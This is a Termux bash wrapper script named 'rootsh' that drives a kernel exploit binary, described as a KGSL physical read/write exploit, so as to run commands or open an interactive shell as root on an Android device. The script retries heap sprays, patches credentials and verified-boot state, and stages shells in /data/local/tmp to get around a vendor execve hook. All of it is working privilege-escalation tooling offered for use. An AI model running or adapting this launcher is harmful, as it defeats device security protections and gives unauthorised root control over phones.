#!/data/data/com.termux/files/usr/bin/bash
# rootsh - run a command, or open an interactive shell, as uid 0.
#
#   rootsh                 # interactive root shell (bash)
#   rootsh bash            # interactive root bash
#   rootsh sh              # interactive root sh
#   rootsh 'id; uname -a'  # run one command as root
#
# Rooted via the KGSL physical-R/W exploit (patches cred + verified_boot_state=1).
# Termux (app-data) binaries cannot be exec'd as uid0 due to a vendor execve
# hook, so interactive app-data shells are staged to /data/local/tmp first.
#
# Env: GB (spray size, default 160), ROOTSH_TRIES (default 15)
set -u
EXE=/data/data/com.termux/files/usr/tmp/opencode/kgroot
DIR=/data/data/com.termux/files/usr/tmp/opencode
HOME_DIR=/data/data/com.termux/files/home
PREFIX_DIR=/data/data/com.termux/files/usr
STAGE=/data/local/tmp
RPATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/bin:$PREFIX_DIR/bin
GB="${GB:-160}"; export GB

if [ ! -x "$EXE" ]; then echo "rootsh: missing exploit $EXE" >&2; exit 127; fi
[ -z "${TERM:-}" ] && TERM=xterm
export TERM

is_shell() {
    case "$(basename -- "$1" 2>/dev/null)" in
        bash|sh|mksh|zsh|ash|dash) return 0 ;;
    esac
    return 1
}

MODE=cmd
SHELLBIN=
STAGE_CMD=
if [ "$#" -eq 0 ]; then
    MODE=shell
    if [ -x "$PREFIX_DIR/bin/bash" ]; then SHELLBIN="$PREFIX_DIR/bin/bash"; else SHELLBIN=/system/bin/sh; fi
elif [ "$#" -eq 1 ] && is_shell "$1"; then
    MODE=shell
    case "$1" in
        /*) SHELLBIN="$1" ;;
        *)  if [ -x "$PREFIX_DIR/bin/$1" ]; then SHELLBIN="$PREFIX_DIR/bin/$1"
            else SHELLBIN="$(command -v -- "$1" 2>/dev/null || echo "/system/bin/$1")"; fi ;;
    esac
    [ -x "$SHELLBIN" ] || SHELLBIN=/system/bin/sh
else
    CMD="$*"
fi

if [ "$MODE" = shell ]; then
    case "$SHELLBIN" in
        "$PREFIX_DIR"/*)
            SHELL_RUN="$STAGE/$(basename -- "$SHELLBIN")"
            STAGE_CMD="[ -x '$SHELL_RUN' ] || { /system/bin/cp '$SHELLBIN' '$SHELL_RUN'; /system/bin/chmod 755 '$SHELL_RUN'; };"
            ;;
        *)  SHELL_RUN="$SHELLBIN" ;;
    esac
fi

attempt=0
MAX="${ROOTSH_TRIES:-15}"

while [ "$attempt" -lt "$MAX" ]; do
    attempt=$((attempt+1))
    OUTF="$DIR/.rootsh.out.$$"
    RCF="$DIR/.rootsh.rc.$$"
    SENT="$DIR/.rootsh.sent.$$"
    LOG="$DIR/.rootsh.log.$$"
    rm -f "$OUTF" "$RCF" "$SENT" "$LOG"
    : > "$OUTF" 2>/dev/null; : > "$RCF" 2>/dev/null

    if [ "$MODE" = shell ]; then
        PAYLOAD="umask 022; export PATH=$RPATH; export HOME=$HOME_DIR; export PREFIX=$PREFIX_DIR; export TERM=$TERM; $STAGE_CMD if [ -r /dev/tty ]; then '$SHELL_RUN' -i </dev/tty >/dev/tty 2>&1; else '$SHELL_RUN' -i; fi; __rc=\$?; echo \$__rc > '$RCF'; : > '$SENT'"
        echo "rootsh: attempt $attempt/$MAX - opening root shell ($(basename -- "$SHELL_RUN"))..." >&2
        KG_CMD="$PAYLOAD" "$EXE" </dev/null >"$LOG" 2>&1
        if [ -f "$SENT" ]; then rc=$(cat "$RCF" 2>/dev/null); rm -f "$OUTF" "$RCF" "$SENT" "$LOG"; exit "${rc:-0}"; fi
    else
        PAYLOAD="umask 022; export PATH=$RPATH; export HOME=$HOME_DIR; export PREFIX=$PREFIX_DIR; { $CMD ; } >'$OUTF' 2>&1; __rc=\$?; echo \$__rc > '$RCF'; : > '$SENT'"
        echo "rootsh: attempt $attempt/$MAX - running as root..." >&2
        KG_CMD="$PAYLOAD" "$EXE" </dev/null >"$LOG" 2>&1
        if [ -f "$SENT" ]; then
            cat "$OUTF" 2>/dev/null
            rc=$(cat "$RCF" 2>/dev/null); [ -z "$rc" ] && rc=0
            rm -f "$OUTF" "$RCF" "$SENT" "$LOG"
            exit "$rc"
        fi
    fi
    sleep 1
done

echo "rootsh: could not obtain root after $attempt attempts (try GB=180)" >&2
rm -f "$OUTF" "$RCF" "$SENT" "$LOG" 2>/dev/null
exit 1
